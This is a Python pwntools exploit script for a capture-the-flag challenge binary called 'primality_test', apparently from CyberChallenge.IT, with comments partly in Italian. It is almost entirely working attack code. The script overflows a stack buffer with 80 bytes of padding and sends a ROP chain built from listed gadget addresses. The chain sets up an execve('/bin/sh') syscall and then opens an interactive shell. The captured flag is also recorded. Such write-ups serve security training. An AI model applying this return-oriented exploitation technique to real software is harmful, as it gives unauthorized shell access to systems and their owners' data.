#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template ./primality_test
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or './primality_test')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        return remote("rop.challs.cyberchallenge.it", 9130)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak *0x{exe.entry:x}
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)

#CCIT{c0d3_r3U5e_FtW}
#HO USATTO ALTRI GADGET E ADESSO FUNZIONA!!!!!
#questo perché da remoto alcuni gadget potrebbero far riferimento alla libc
#o a cose che in realtà non si trovano lì a quell'indirizzo, quindi non utilizzabili


''' dalla rop chain:
0x08048606: pop eax; int 0x80; 
0x08048606: pop eax; int 0x80; pop ebx; pop ecx; ret; 
0x080488f7: pop ebp; lea esp, [ecx - 4]; ret; 
0x08048873: pop ebp; cld; leave; ret; 
0x0804872b: pop ebp; ret; 
0x080488f6: pop ebx; pop ebp; lea esp, [ecx - 4]; ret; 
0x08048609: pop ebx; pop ecx; ret; 
0x08048958: pop ebx; pop esi; pop edi; pop ebp; ret; 
0x08048435: pop ebx; ret; 
0x080488f5: pop ecx; pop ebx; pop ebp; lea esp, [ecx - 4]; ret; 
0x0804860a: pop ecx; ret; 
0x0804895a: pop edi; pop ebp; ret; 
0x0804860c: pop edx; ret; 
0x08048959: pop esi; pop edi; pop ebp; ret; 
'''


out= 0x61616175
offset= 80
binsh= 0x8048991

popeax=0x08048606       #pop eax; int 0x80; pop ebx; pop ecx; ret; 
popebx= 0x08048609      #pop ebx; pop ecx; ret;


io = start()

payload= flat(
    b"A"*offset,
    popebx, binsh, 0,
    popeax, 11, 0, 0,
)


io.recvuntil(b"Enter a number: ")
io.sendline(payload)

# shellcode = asm(shellcraft.sh())
# payload = fit({
#     32: 0xdeadbeef,
#     'iaaa': [1, 2, 'Hello', 3]
# }, length=128)
# io.send(payload)
# flag = io.recv(...)
# log.success(flag)

io.interactive()

